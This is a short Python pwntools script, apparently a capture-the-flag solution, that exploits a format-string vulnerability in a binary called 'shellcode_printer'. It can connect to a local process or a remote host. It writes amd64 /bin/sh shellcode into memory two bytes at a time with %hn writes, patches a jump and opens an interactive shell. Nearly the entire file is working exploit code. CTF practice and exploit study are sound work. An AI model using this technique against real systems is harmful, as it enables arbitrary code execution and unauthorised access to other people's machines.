from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./shellcode_printer_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def write_payload(payload, _end):
    for i in range(0, len(payload), 2):
        chunk = int.from_bytes(payload[i:i+2], 'little')
        sla(b'Enter a format string: ', b'%' + str(chunk).encode() + b'c%6$hn')
    print(b'%' + str(_end).encode() + b'c%6$ln')
    print(len(b'%' + str(_end).encode() + b'c%6$ln'))
    sa(b'Enter a format string: ', b'%' + str(_end).encode() + b'c%6$ln\n\n\n')

def main():
    payload = asm(shellcraft.amd64.linux.sh())
    payload += b'\x00' * (len(payload) % 2)
    write_payload(payload, int.from_bytes(b'\xEB\xCE', 'little'))
    check()

if __name__ == "__main__":
    main()
